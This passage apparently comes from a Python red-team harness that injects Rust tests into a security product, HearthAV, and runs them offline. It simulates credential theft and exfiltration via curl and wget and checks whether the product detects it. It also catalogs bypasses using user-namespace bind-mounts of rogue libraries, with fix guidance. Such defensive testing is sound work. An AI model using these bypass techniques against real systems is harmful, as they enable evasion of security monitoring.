            rej_live_host_bind, rej_mismatch_ino, rej_mismatch_dev, good_ino, evil_ino
        );
        println!(
            "L5R5_RUST:L5R5-1A-03:{{\"rej_usrlib_bind\":{}}}",
            rej_usrlib_bind
        );
        println!(
            "L5R5_RUST:L5R5-1A-04:{{\"env_over_none\":{},\"env_vars_rej\":{},\"tracer_rej\":{},\"sym_chain_ok\":{},\"rc01_ok\":{}}}",
            env_over_none, env_vars_rej, tracer_rej, sym_chain_ok, rc01_ok
        );
        println!(
            "L5R5_RUST:L5R5-1A-05:{{\"matched_4\":{},\"live_4_accepted\":{},\"native_libffi_accepted\":{}}}",
            matched_4, live_4_accepted, native_libffi_accepted
        );
    }

    #[test]
    fn l5r5_1c_01_live_rust_listener_request_verified_vs_python_send_wall_cue() {
        use std::os::fd::AsRawFd;
        let uid = unsafe { libc::getuid() };
        let tmp = std::env::temp_dir().join(format!("l5r5_ipc_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&tmp);
        std::fs::create_dir_all(&tmp).unwrap();
        std::fs::set_permissions(&tmp, std::fs::Permissions::from_mode(0o700)).unwrap();
        let sock_path = tmp.join("wall-cues");

        let mut listener = ipc::Listener::bind(&sock_path, 0o600).expect("bind real hearth_ipc::Listener");
        let py_code = format!(
            "import sys; from pathlib import Path; from types import SimpleNamespace; \
             sys.path.insert(0, '/repo/HearthAV/src/monitoring'); import hearth_mesh; \
             cue = SimpleNamespace(cue_kind='wall.mesh_egress_hold', target_pid=8842, lineage_token=0xCAFE55, target_ioc='', target_peer=0, ttl_seconds=60); \
             res = hearth_mesh.send_wall_cue_ipc(cue, sock_path=Path({:?}), verify_owner=False); \
             print('PY_SEND_RESULT:' + str(res))",
            sock_path.to_str().unwrap()
        );
        let child = std::process::Command::new("python3")
            .args(["-B", "-c", &py_code])
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            .spawn()
            .expect("spawn python3 client");

        let mut rejected_by_rust = false;
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(3);
        while std::time::Instant::now() < deadline {
            let mut pfd = libc::pollfd {
                fd: listener.wait_fd().as_raw_fd(),
                events: libc::POLLIN,
                revents: 0,
            };
            let prc = unsafe { libc::poll(&mut pfd, 1, 50) };
            if prc > 0 {
                std::thread::sleep(std::time::Duration::from_millis(5));
                let accepted = listener
                    .request_verified(|| Some(uid), is_verified_alerts_peer)
                    .expect("request_verified");
                rejected_by_rust = accepted.is_none();
                break;
            }
        }

        let output = child.wait_with_output().expect("wait python3");
        let stdout = String::from_utf8_lossy(&output.stdout);
        let py_returned_true = stdout.contains("PY_SEND_RESULT:True");
        let py_returned_false = stdout.contains("PY_SEND_RESULT:False");
        let _ = std::fs::remove_dir_all(&tmp);
        println!(
            "L5R5_RUST:L5R5-1C-01:{{\"rejected_by_rust\":{},\"py_returned_false\":{},\"py_returned_true\":{}}}",
            rejected_by_rust, py_returned_false, py_returned_true
        );
    }
}
'''
    return (
        tpl.replace("__ROGUE_TAB_JSON__", rogue_tab_line)
        .replace("__ROGUE_DBL_JSON__", rogue_dbl_line)
        .replace("__ROGUE_NESTED_JSON__", rogue_nested_line)
        .replace("__HOST_DESK_BIND_JSON__", host_desk_bind_line)
        .replace("__HOST_USRLIB_BIND_JSON__", host_usrlib_bind_line)
    )


def _build_hearthd_wall_r5_snippet(wire_frames: dict[str, str], num_peer_hash: int) -> str:
    tpl = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r5_hearthd_wall_probes {
    use super::*;
    use std::net::{IpAddr, Ipv4Addr};

    fn mk_ev(uid: u32, pid: u32, start: u64, kind: hearth_abi::Kind, class: hearth_abi::Class, ts: u64, dst: [u8; 4], port: u16) -> hearth_abi::Event {
        let mut b = [0u8; 128];
        b[..8].copy_from_slice(&ts.to_le_bytes());
        b[8..16].copy_from_slice(&start.to_le_bytes());
        b[24..32].copy_from_slice(&4u64.to_le_bytes());
        b[32..40].copy_from_slice(&(900u64 + pid as u64).to_le_bytes());
        b[48..52].copy_from_slice(&pid.to_le_bytes());
        b[56..60].copy_from_slice(&7u32.to_le_bytes());
        b[60] = kind as u8;
        b[64] = class as u8;
        b[68..72].copy_from_slice(&uid.to_le_bytes());
        b[72..78].copy_from_slice(b"r5wire");
        if matches!(kind, hearth_abi::Kind::Connect | hearth_abi::Kind::Sendmsg) {
            b[104..108].copy_from_slice(&dst);
            b[120..122].copy_from_slice(&port.to_le_bytes());
            b[122] = 2;
            b[123] = 6;
        }
        hearth_abi::Event::parse(&b).expect("valid r5 ev")
    }

    #[test]
    fn l5r5_1c_02_four_wire_frames_and_enforcement() {
        let mut wall = Wall::for_mesh_test();
        let ts = 30 * SECOND;
        let f_scr: &str = __F_SCR__;
        let f_hold: &str = __F_HOLD__;
        let f_num: &str = __F_NUM__;
        let f_str: &str = __F_STR__;
        let acc_scr = wall.apply_mesh_cue(1000, f_scr.as_bytes(), ts);
        let acc_hold = wall.apply_mesh_cue(1000, f_hold.as_bytes(), ts);
        let acc_num = wall.apply_mesh_cue(1000, f_num.as_bytes(), ts);
        let acc_str = wall.apply_mesh_cue(1000, f_str.as_bytes(), ts);

        let eng = wall.engine.as_mut().expect("engine");
        let dst_other_ip = Ipv4Addr::new(192, 0, 2, 77);
        let mk_ws = |pid: u32, start: u64, cookie: u64, dst: Ipv4Addr, port: u16, t: u64| hearth_abi::WallSample {
            ts: t, pid, uid: 1000, start, cgroup: 4, cookie, lineage: start ^ (u64::from(pid) << 32),
            dev: 7, ino: 900u64 + pid as u64, generation: 0, taint_flags: 0, zone_id: 0,
            remote: IpAddr::V4(dst), local: IpAddr::V4(Ipv4Addr::new(10, 0, 0, 5)),
            port, local_port: 53333, protocol: 6, seq: 0, ingress: false, tcp_flags: 0x18,
            payload_len: 1024, payload: Vec::new(),
        };

        let ex_scr = mk_ev(1000, 7310, 73100, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0);
        eng.exec_provenance(&ex_scr, "/usr/bin/git");
        eng.event(&ex_scr);
        eng.event(&mk_ev(1000, 7310, 73100, hearth_abi::Kind::Open, hearth_abi::Class::Credential, ts + 200, [0; 4], 0));
        eng.sample(&mk_ws(7310, 73100, 8901, Ipv4Addr::new(169, 254, 169, 254), 80, ts + SECOND));
        let mut trig_scr = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.mesh_egress_scrutiny") && d.level == hearth_wall::Level::Sever {
                trig_scr = true;
            }
        }

        eng.event(&mk_ev(1000, 7311, 73110, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0));
        eng.sample(&mk_ws(7311, 73110, 8902, dst_other_ip, 443, ts + SECOND));
        let mut trig_hold = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.mesh_egress_hold") && d.level == hearth_wall::Level::Sever {
                trig_hold = true;
            }
        }

        eng.event(&mk_ev(1000, 7312, 73120, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0));
        eng.event(&mk_ev(1000, 7312, 73120, hearth_abi::Kind::Connect, hearth_abi::Class::Tcp, ts + SECOND, [203, 0, 113, 44], 8443));
        let mut trig_num = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.watch_ioc") {
                trig_num = true;
            }
        }

        eng.event(&mk_ev(1000, 7313, 73130, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0));
        eng.event(&mk_ev(1000, 7313, 73130, hearth_abi::Kind::Connect, hearth_abi::Class::Tcp, ts + SECOND, [198, 51, 100, 88], 443));
        let mut trig_str = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.watch_ioc") {
                trig_str = true;
            }
        }

        let num_key_match = wall.has_mesh_watch_ioc(__NUM_HASH__u64, ts + SECOND);
        let str_ep_match = wall.has_mesh_watch_ioc(hearth_wall::watch_ioc_key(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 88)), 443), ts + SECOND);
        println!(
            "L5R5_RUST:L5R5-1C-02:{{\"acc_scr\":{},\"acc_hold\":{},\"acc_num\":{},\"acc_str\":{},\"trig_scr\":{},\"trig_hold\":{},\"trig_num\":{},\"trig_str\":{},\"num_key_match\":{},\"str_ep_match\":{}}}",
            acc_scr, acc_hold, acc_num, acc_str, trig_scr, trig_hold, trig_num, trig_str, num_key_match, str_ep_match
        );
    }

    #[test]
    fn l5r5_1d_01_rust_uid_boundary_matrix() {
        let ts = 12 * hearth_abi::SECOND;
        let mut acc = 0u32;
        for uid in [60000u32, 60001, 61000, 62222, 65500, 65533] {
            let mut b = [0u8; 128];
            b[..8].copy_from_slice(&ts.to_le_bytes());
            b[8..16].copy_from_slice(&66u64.to_le_bytes());
            b[24..32].copy_from_slice(&4u64.to_le_bytes());
            b[32..40].copy_from_slice(&88u64.to_le_bytes());
            b[48..52].copy_from_slice(&99u32.to_le_bytes());
            b[56..60].copy_from_slice(&7u32.to_le_bytes());
            b[60] = hearth_abi::Kind::Exec as u8;
            b[64] = hearth_abi::Class::MemfdExec as u8;
            b[68..72].copy_from_slice(&uid.to_le_bytes());
            b[72..77].copy_from_slice(b"r5uid");
            let Ok(ex) = hearth_abi::Event::parse(&b) else { continue; };
            let mut w = hearth_wall::Engine::new(hearth_wall::Mode::Autonomous);
            w.event(&ex);
            let s = hearth_abi::WallSample {
                ts: ts + hearth_abi::SECOND, pid: 99, uid, start: 66, cgroup: 4, cookie: 995,
                lineage: 66 ^ (99u64 << 32), dev: 7, ino: 88, generation: 0,
                taint_flags: hearth_abi::MEMFD, zone_id: 0,
                remote: IpAddr::V4(Ipv4Addr::new(169, 254, 169, 254)),
                local: IpAddr::V4(Ipv4Addr::new(10, 0, 0, 5)),
                port: 80, local_port: 50333, protocol: 6, seq: 0, ingress: false, tcp_flags: 2,
                payload_len: 0, payload: Vec::new(),
            };
            w.sample(&s);
            let Some(dec) = w.pop() else { continue; };
            let plan = responses::Responses::default().plan(&dec, WallMode::Autonomous, ts + hearth_abi::SECOND, std::time::Duration::from_secs(10));
            if dec.level == hearth_wall::Level::Sever && plan.is_some_and(|p| p.action == WallAction::Deny && p.target.uid == uid) {
                acc += 1;
            }
        }
        let mut rej = 0u32;
        for uid in [0u32, 999, 65534, 65535] {
            let mut b = [0u8; 128];
            b[..8].copy_from_slice(&ts.to_le_bytes());
            b[8..16].copy_from_slice(&66u64.to_le_bytes());
            b[24..32].copy_from_slice(&4u64.to_le_bytes());
            b[32..40].copy_from_slice(&88u64.to_le_bytes());
            b[48..52].copy_from_slice(&99u32.to_le_bytes());
            b[56..60].copy_from_slice(&7u32.to_le_bytes());
            b[60] = hearth_abi::Kind::Exec as u8;
            b[64] = hearth_abi::Class::MemfdExec as u8;
            b[68..72].copy_from_slice(&uid.to_le_bytes());
            b[72..77].copy_from_slice(b"r5uid");
            if hearth_abi::Event::parse(&b).is_err() && !hearth_abi::is_user_uid(uid) {
                rej += 1;
            }
        }
        println!("L5R5_RUST:L5R5-1D-01:{{\"rust_acc\":{},\"rust_rej\":{}}}", acc, rej);
    }
}
'''
    return (
        tpl.replace("__F_SCR__", json.dumps(wire_frames.get("scrutiny", "")))
        .replace("__F_HOLD__", json.dumps(wire_frames.get("hold", "")))
        .replace("__F_NUM__", json.dumps(wire_frames.get("watch_ioc_num", "")))
        .replace("__F_STR__", json.dumps(wire_frames.get("watch_ioc_str", "")))
        .replace("__NUM_HASH__", str(num_peer_hash))
    )


RUST_WALL_R5_PROBES = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r5_wall_probes {
    use super::*;
    use hearth_abi::{Class, Kind, INTERPRETER, SECOND, WALL_USER_IMAGE};
    use std::net::{IpAddr, Ipv4Addr};

    fn mk_ev(uid: u32, pid: u32, start: u64, kind: Kind, class: Class, ts: u64, dst: [u8; 4], port: u16, fam: u8, proto: u8) -> Event {
        let mut b = [0u8; 128];
        b[..8].copy_from_slice(&ts.to_le_bytes());
        b[8..16].copy_from_slice(&start.to_le_bytes());
        b[24..32].copy_from_slice(&4u64.to_le_bytes());
        b[32..40].copy_from_slice(&(800u64 + pid as u64).to_le_bytes());
        b[48..52].copy_from_slice(&pid.to_le_bytes());
        b[56..60].copy_from_slice(&7u32.to_le_bytes());
        b[60] = kind as u8;
        b[64] = class as u8;
        b[68..72].copy_from_slice(&uid.to_le_bytes());
        b[72..78].copy_from_slice(b"r5wall");
        if matches!(kind, Kind::Connect | Kind::Sendmsg) {
            if fam == 2 {
                b[104..108].copy_from_slice(&dst);
                b[120..122].copy_from_slice(&port.to_le_bytes());
            }
            b[122] = fam;
            b[123] = proto;
        }
        Event::parse(&b).expect("valid r5 wall event")
    }

    fn mk_s(uid: u32, pid: u32, start: u64, cookie: u64, ts: u64, dst: Ipv4Addr, port: u16, len: u32, ingress: bool, taints: u32) -> WallSample {
        WallSample {
            ts, pid, uid, start, cgroup: 4, cookie, lineage: start ^ (u64::from(pid) << 32),
            dev: 7, ino: 800u64 + pid as u64, generation: 0, taint_flags: taints, zone_id: 0,
            remote: IpAddr::V4(dst), local: IpAddr::V4(Ipv4Addr::new(10, 0, 0, 5)),
            port, local_port: 53001, protocol: 6, seq: 0, ingress, tcp_flags: 0x18,
            payload_len: len, payload: Vec::new(),
        }
    }

    fn max_lvl(w: &mut Engine) -> Option<Level> {
        let mut best: Option<Level> = None;
        while let Some(d) = w.pop() {
            best = Some(best.map_or(d.level, |c| c.max(d.level)));
        }
        best
    }

    #[test]
    fn l5r5_1c_03_04_rc15_cred_exfil_and_8_benign_twins() {
        let ts0 = 22 * SECOND;
        let dst = Ipv4Addr::new(203, 0, 113, 55);
        let run_up = |path: &str, read_cred: bool, chunks: u64| -> String {
            let mut w = Engine::new(Mode::Autonomous);
            let ex = mk_ev(1000, 420, 4200, Kind::Exec, Class::Other, ts0, [0; 4], 0, 0, 0);
            w.exec_provenance(&ex, path);
            w.event(&ex);
            let cls = if read_cred { Class::Credential } else { Class::Other };
            w.event(&mk_ev(1000, 420, 4200, Kind::Open, cls, ts0 + 1, [0; 4], 0, 0, 0));
            let mut best: Option<Level> = None;
            for k in 0..chunks {
                w.sample(&mk_s(1000, 420, 4200, 9201, ts0 + 10_000 + k * 1_000_000, dst, 443, 64 * 1024, false, 0));
                if let Some(l) = max_lvl(&mut w) {
                    best = Some(best.map_or(l, |c| c.max(l)));
                }
            }
            format!("{:?}", best)
        };
        let curl_3m = run_up("/usr/bin/curl", true, 48);
        let curl_10m = run_up("/usr/bin/curl", true, 160);
        let wget_3m = run_up("/usr/bin/wget", true, 48);
        let wget_10m = run_up("/usr/bin/wget", true, 160);

        let b_curl_4m = run_up("/usr/bin/curl", false, 64);
        let b_wget_4m = run_up("/usr/bin/wget", false, 64);
        let b_rsync = run_up("/usr/bin/rsync", true, 64);
        let b_firefox = run_up("/usr/lib/firefox/firefox", false, 64);
        let b_ssh = run_up("/usr/bin/ssh", false, 64);
        let b_openvpn = run_up("/usr/sbin/openvpn", false, 64);
        let b_cargo = run_up("/usr/bin/cargo", false, 64);
        let b_git = run_up("/usr/bin/git", false, 64);

        println!(
            "L5R5_RUST:L5R5-1C-03:{{\"curl_3m\":{:?},\"curl_10m\":{:?},\"wget_3m\":{:?},\"wget_10m\":{:?}}}",
            curl_3m, curl_10m, wget_3m, wget_10m
        );
        println!(
            "L5R5_RUST:L5R5-1C-04:{{\"curl\":{:?},\"wget\":{:?},\"rsync\":{:?},\"firefox\":{:?},\"ssh\":{:?},\"openvpn\":{:?},\"cargo\":{:?},\"git\":{:?}}}",
            b_curl_4m, b_wget_4m, b_rsync, b_firefox, b_ssh, b_openvpn, b_cargo, b_git
        );
    }

    #[test]
    fn l5r5_1d_02_03_uid_storm_and_covert_af() {
        let ts0 = 45 * SECOND;
        let dst = Ipv4Addr::new(203, 0, 113, 105);
        let run_storm = |num_lin: u64, per_lin: u64| -> (bool, String, String, String, Vec<String>) {
            let mut w = Engine::new(Mode::Autonomous);
            for k in 0..per_lin {
                for lin in 1..=num_lin {
                    w.flood.observe(1000, 0x9000 + lin, ts0 + (k * num_lin + lin) * 100);
                }
            }
            w.telemetry_flood_attributed(1000, 0, ts0 + SECOND);
            let loss = w.loss;

            w.event(&mk_ev(1000, 521, 5210, Kind::Exec, Class::Other, ts0 + 2 * SECOND, [0; 4], 0, 0, 0));
            w.sample(&mk_s(1000, 521, 5210, 9621, ts0 + 2 * SECOND + 5000, dst, 443, 1024, false, WALL_USER_IMAGE));
            let atk_unver = format!("{:?}", max_lvl(&mut w));

            let ex_py = mk_ev(1000, 522, 5220, Kind::Exec, Class::Interpreter, ts0 + 2 * SECOND, [0; 4], 0, 0, 0);
            w.exec_provenance(&ex_py, "/usr/bin/python3");
            w.event(&ex_py);
            w.sample(&mk_s(1000, 522, 5220, 9622, ts0 + 2 * SECOND + 6000, dst, 443, 1024, false, INTERPRETER));
            let atk_py = format!("{:?}", max_lvl(&mut w));

            let ex_c = mk_ev(1000, 523, 5230, Kind::Exec, Class::Other, ts0 + 2 * SECOND, [0; 4], 0, 0, 0);
            w.exec_provenance(&ex_c, "/usr/bin/curl");
            w.event(&ex_c);
            w.event(&mk_ev(1000, 523, 5230, Kind::Open, Class::Credential, ts0 + 2 * SECOND + 100, [0; 4], 0, 0, 0));
            w.sample(&mk_s(1000, 523, 5230, 9623, ts0 + 2 * SECOND + 7000, dst, 443, 1024, false, 0));
            let atk_curl = format!("{:?}", max_lvl(&mut w));

            let apps = [
                (621u32, "/usr/bin/rsync", 9721u64),
                (622, "/usr/bin/borg", 9722),
                (623, "/usr/bin/thunderbird", 9723),
                (624, "/usr/bin/git", 9724),
                (625, "/usr/lib/firefox/firefox", 9725),
                (626, "/usr/bin/ssh", 9726),
            ];
            let mut bres = Vec::new();
            for (pid, path, cookie) in apps {
                let st = 9100 + pid as u64;
                let bx = mk_ev(1000, pid, st, Kind::Exec, Class::Other, ts0 + 3 * SECOND, [0; 4], 0, 0, 0);
                w.exec_provenance(&bx, path);
                w.event(&bx);
                w.sample(&mk_s(1000, pid, st, cookie, ts0 + 3 * SECOND + 10_000, dst, 443, 1024, false, 0));
                bres.push(format!("{:?}", max_lvl(&mut w)));
            }
            (loss, atk_unver, atk_py, atk_curl, bres)
        };

        let s12 = run_storm(12, 12);
        let s90 = run_storm(90, 4);

        let mut covert_hits = 0u32;
        let mut wc = Engine::new(Mode::Autonomous);
        wc.event(&mk_ev(1000, 721, 7210, Kind::Exec, Class::Other, ts0, [0; 4], 0, 0, 0));
        for (idx, fam) in [17u8, 40u8, 44u8].into_iter().enumerate() {
            let ev = mk_ev(1000, 721, 7210, Kind::Connect, Class::Udp, ts0 + (idx as u64 + 1) * 61 * SECOND, [0; 4], 0, fam, 0);
            wc.event(&ev);
            while let Some(d) = wc.pop() {
                if d.factors.contains(&"wall.covert_protocol") {
                    covert_hits += 1;
                    break;
                }
            }
        }

        println!(
            "L5R5_RUST:L5R5-1D-02:{{\"loss_12\":{},\"loss_90\":{},\"unver_12\":{:?},\"py_12\":{:?},\"curl_12\":{:?},\"unver_90\":{:?},\"py_90\":{:?},\"curl_90\":{:?},\"covert_hits\":{}}}",
            s12.0, s90.0, s12.1, s12.2, s12.3, s90.1, s90.2, s90.3, covert_hits
        );
        println!(
            "L5R5_RUST:L5R5-1D-03:{{\"b12\":{:?},\"b90\":{:?}}}",
            s12.4, s90.4
        );
    }
}
'''

RUST_MIRAGE_R5_PROBES = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r5_mirage_probes {
    use super::*;
    use std::net::{IpAddr, Ipv6Addr};

    #[test]
    fn l5r5_1a_04_mirage_rc02_regression() {
        let eng = MirageEngine::new(SipKey::new(0x3344_5566_7788_99AA, 0xAA99_8877_6655_4433), PowerProfile::AcPower);
        let mut ok = true;
        for p in 0..6u16 {
            let src = IpAddr::V6(Ipv6Addr::new(0x2001, 0x0db8, 0, 0, 0, 0, 0, 0x50 + p));
            let dst = IpAddr::V6(Ipv6Addr::new(0x2001, 0x0db8, 0, 0, 0, 0, 0, 5));
            let r = eng.build_synack(src, dst, 44000 + p, 443, 95, 130 * hearth_abi::SECOND).expect("reply");
            if r.window != r.persona.init_window || r.window == 16 {
                ok = false;
            }
        }
        println!("L5R5_RUST:L5R5-1A-04-MIRAGE:{{\"rc02_ok\":{}}}", ok);
    }
}
'''


def run_docker_rust_probes(
    kvm_1a_maps: dict[str, Any],
    kvm_1c_wire: dict[str, Any],
    host_userns: dict[str, Any],
) -> tuple[dict[str, dict[str, Any]], bool]:
    uid = os.getuid()
    gid = os.getgid()
    cargo_src = Path.home() / ".cargo"

    defenses_snip = _build_defenses_r5_snippet(kvm_1a_maps, host_userns)
    hearthd_wall_snip = _build_hearthd_wall_r5_snippet(
        kvm_1c_wire["frames"], int(kvm_1c_wire["num_peer_hash"])
    )

    with tempfile.TemporaryDirectory(prefix="l5r5_rust_snips_") as td:
        td_path = Path(td)
        (td_path / "wall_r5.rs").write_text(RUST_WALL_R5_PROBES, encoding="utf-8")
        (td_path / "mirage_r5.rs").write_text(RUST_MIRAGE_R5_PROBES, encoding="utf-8")
        (td_path / "defenses_r5.rs").write_text(defenses_snip, encoding="utf-8")
        (td_path / "hearthd_wall_r5.rs").write_text(hearthd_wall_snip, encoding="utf-8")

        script = (
            "set -e; "
            "rm -rf /tmp/l5r5_work && mkdir -p /tmp/l5r5_work; "
            "ln -s /repo/HearthAV/confinement /tmp/l5r5_work/confinement; "
            "cp -a /repo/HearthAV/core /tmp/l5r5_work/core; "
            "cat /snippets/wall_r5.rs >> /tmp/l5r5_work/core/crates/hearth-wall/src/lib.rs; "
            "cat /snippets/mirage_r5.rs >> /tmp/l5r5_work/core/crates/hearth-wall/src/inbound/mirage.rs; "
            "cat /snippets/defenses_r5.rs >> /tmp/l5r5_work/core/bins/hearthd/src/defenses.rs; "
            "cat /snippets/hearthd_wall_r5.rs >> /tmp/l5r5_work/core/bins/hearthd/src/wall.rs; "
            "cd /tmp/l5r5_work/core; "
            "cargo test --offline --locked -p hearth-wall --lib behavior::tests::asymmetric_egress_requires_multiple_samples_and_excludes_backups; "
            "cargo test --offline --locked -p hearth-wall --lib l5r5_ -- --nocapture; "
            "cargo test --offline --locked -p hearthd --features live --bin hearthd l5r5_ -- --nocapture"
        )
        cmd = [
            "docker", "run", "--rm", "--network", "none",
            "-u", f"{uid}:{gid}",
            "-v", f"{REPO_ROOT}:/repo:ro",
            "-v", f"{td_path}:/snippets:ro",
            "-v", f"{cargo_src}:/opt/cargo_ro:ro",
            "-e", "CARGO_HOME=/opt/cargo_ro",
            "-e", "CARGO_TARGET_DIR=/tmp/target",
            "hearthav-lab:phase3",
            "sh", "-c", script,
        ]
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=420)
        if proc.returncode != 0:
            raise RuntimeError(f"Docker Rust Law 5 R5 failed (rc={proc.returncode}):\n{proc.stdout[-2500:]}\n{proc.stderr[-2500:]}")

    parsed: dict[str, dict[str, Any]] = {}
    for line in proc.stdout.splitlines():
        if line.startswith("L5R5_RUST:"):
            _, pid, payload_json = line.split(":", 2)
            parsed[pid] = json.loads(payload_json)
    backup_test_ok = "behavior::tests::asymmetric_egress_requires_multiple_samples_and_excludes_backups ... ok" in proc.stdout
    return parsed, backup_test_ok


# ---------------------------------------------------------------------------
# New Root Cause Registry (Populated Exclusively from Empirically Broken Probes)
# ---------------------------------------------------------------------------
def build_new_root_causes(results: dict[str, dict[str, Any]]) -> list[dict[str, Any]]:
    broken_ids = {r["root_cause_id"] for r in results.values() if (not r["defended"]) and r.get("root_cause_id")}
    catalog = [
        {
            "id": "RC-25",
            "severity": "HIGH",
            "workstream": "1A",
            "keeps_open": "RC-24",
            "title": "is_allowed_desktop_native_lib() omits exact m.ino()==map_inode & m.dev()==map_dev verification, allowing unprivileged CLONE_NEWUSER|CLONE_NEWNS bind-mount of 0o666 rogue .so over 0o644 desktop_dir/libhi_core.so to pass maps_has_untrusted_exec_for()",
            "location": "HearthAV/core/bins/hearthd/src/defenses.rs:307-361",
            "exploit_poc": results.get("L5R5-1A-02", {}).get("evidence", ""),
            "fix_guidance": (
                "In `HearthAV/core/bins/hearthd/src/defenses.rs:307-361`: (1) parse column 4 (`dev` hex `major:minor`) "
                "in `split_maps_fields()` via `u32::from_str_radix(..., 16)` and `libc::makedev(major, minor)` alongside "
                "`inode: u64`; (2) in `is_allowed_desktop_native_lib(..., check_fs=true)`, require "
                "`m.ino() == map_inode && m.dev() == map_dev && m.nlink() == 1` (not merely `map_inode != 0`); "
                "(3) add Rust unit tests asserting mismatched `map_inode` and mismatched `map_dev` are rejected (`true`)."
            ),
        },
        {
            "id": "RC-26",
            "severity": "HIGH",
            "workstream": "1A",
            "keeps_open": None,
            "title": "is_verified_alerts_peer() omits /proc/{pid}/ns/user == /proc/self/ns/user verification and maps_has_untrusted_exec_for(&maps, None) trusts /usr/lib/* purely by path prefix, allowing unprivileged CLONE_NEWUSER|CLONE_NEWNS bind-mount constructor execution over /usr/lib/* DSOs",
            "location": "HearthAV/core/bins/hearthd/src/defenses.rs:391-511",
            "exploit_poc": results.get("L5R5-1A-03", {}).get("evidence", ""),
            "fix_guidance": (
                "In `HearthAV/core/bins/hearthd/src/defenses.rs:432-511` (`is_verified_alerts_peer`), reject any non-root "
                "peer whose `/proc/{pid}/ns/user` symlink target does not equal `/proc/self/ns/user` (`fs::read_link`), "
                "eliminating ALL unprivileged `CLONE_NEWUSER | CLONE_NEWNS` mount-namespace spoofing across `/usr/lib/*`, "
                "`/usr/bin/*`, and desktop libs with zero false positives (note: `hearthd.service` uses `RestrictNamespaces=yes` "
                "and stays in the initial user namespace while `ProtectSystem=strict`/`PrivateTmp=yes` only isolate `ns/mnt`). "
                "Additionally verify `fs::metadata(path)` `(dev, ino)` match for live `trusted_prefix` mappings."
            ),
        },
    ]
    return [rc for rc in catalog if rc["id"] in broken_ids]


def main() -> int:
    ap = argparse.ArgumentParser(description="Quiet Shield v1 Independent Red-Team Suite — Law 5 Round 5 (Law5-R5)")
    ap.add_argument("--kvm-worker", action="store_true", help="Internal mode: execute KVM-side probes and emit JSON")
    ap.add_argument("--output", default=str(DEFAULT_REPORT_PATH), help="Output JSON report path")
    args = ap.parse_args()

    if args.kvm_worker:
        res = run_kvm_worker()
        print("L5R5_KVM_JSON:" + json.dumps(res, sort_keys=True))
        return 0

    probes = build_probe_catalog()
    overlap, prior_checked = verify_zero_sha256_overlap_336(probes)
    print(f"[Law5-R5] Catalog built: {len(probes)} probes | SHA-256 overlap with {prior_checked} prior items (240+32+26+20+18): {overlap}")

    print("[Law5-R5] Running Modality 1: Host Python + Host Linux unprivileged userns bind-mount probes...")
    py_shared = run_host_python_probes()
    host_userns = py_shared["host_userns"]

    print("[Law5-R5] Running Modality 2: Host C11 harnesses (real 3-arg sensor.bpf.c, self.bpf.c)...")
    c11_shared = run_host_c11_probes()

    print("[Law5-R5] Running Modality 3: Air-gapped Linux 6.8 KVM worker via vm_runner.py...")
    kvm_cmd = [
        sys.executable,
        str(HEARTH_ROOT / "tests/vm/hearthshell_vm_lab/vm_runner.py"),
        "exec",
        "--timeout", "120",
        "--cmd", "python3 -B /workspace/research/quiet_shield_v1/redteam/run_rt_law5_r5.py --kvm-worker",
    ]
    kvm_proc = subprocess.run(kvm_cmd, cwd=REPO_ROOT, capture_output=True, text=True, timeout=180)
    kvm_line = next((ln for ln in kvm_proc.stdout.splitlines() if ln.startswith("L5R5_KVM_JSON:")), None)
    if kvm_proc.returncode != 0 or kvm_line is None:
        raise RuntimeError(f"KVM Law5-R5 worker failed (rc={kvm_proc.returncode}):\n{kvm_proc.stdout[-2000:]}\n{kvm_proc.stderr[-2000:]}")
    kvm_res = json.loads(kvm_line.split("L5R5_KVM_JSON:", 1)[1])
    kvm_1a_maps = kvm_res.pop("_kvm_1a_maps")
    kvm_1c_wire = kvm_res.pop("_kvm_1c_wire")

    print("[Law5-R5] Running Modality 4: Offline Docker Rust probes (hearthav-lab:phase3, /repo:ro, --network none)...")
    rust_parsed, backup_test_ok = run_docker_rust_probes(kvm_1a_maps, kvm_1c_wire, host_userns)

    all_results: dict[str, dict[str, Any]] = {}
    all_results.update(kvm_res)

    # Combine Host Python 3-manifest parity into L5R5-1E-02
    e02 = all_results["L5R5-1E-02"]
    e02_ok = bool(e02["passed"]) and bool(py_shared["rc10_manifests_ok"])
    all_results["L5R5-1E-02"] = {
        "defended": e02_ok,
        "passed": e02_ok,
        "root_cause_id": None if e02_ok else "RC-10",
        "evidence": f"{e02['evidence']}, all_3_manifests_byte_match={py_shared['rc10_manifests_ok']}.",
    }

    # Assemble Workstream 1A
    r1a01 = rust_parsed["L5R5-1A-01"]
    kvm_rogues_captured = bool(kvm_1a_maps["rogue_tab_lines"]) and bool(kvm_1a_maps["rogue_dbl_lines"]) and bool(kvm_1a_maps["rogue_nested_lines"])
    def_1a01 = kvm_rogues_captured and all(r1a01.values())
    all_results["L5R5-1A-01"] = {
        "defended": def_1a01,
        "passed": def_1a01,
        "root_cause_id": None if def_1a01 else "RC-24",
        "evidence": (
            f"KVM captured tab/dbl-space/nested rogue lines={kvm_rogues_captured}; compiled Rust split_maps_fields/maps_has_untrusted_exec_for "
            f"{sum(1 for v in r1a01.values() if v)}/{len(r1a01)} rejected: tab={r1a01['rej_tab']}, dbl_space={r1a01['rej_dbl']}, "
            f"nested_space={r1a01['rej_nested_space']}, fake_vdso={r1a01['rej_fake_vdso']}, fake_vsyscall={r1a01['rej_fake_vsyscall']}, "
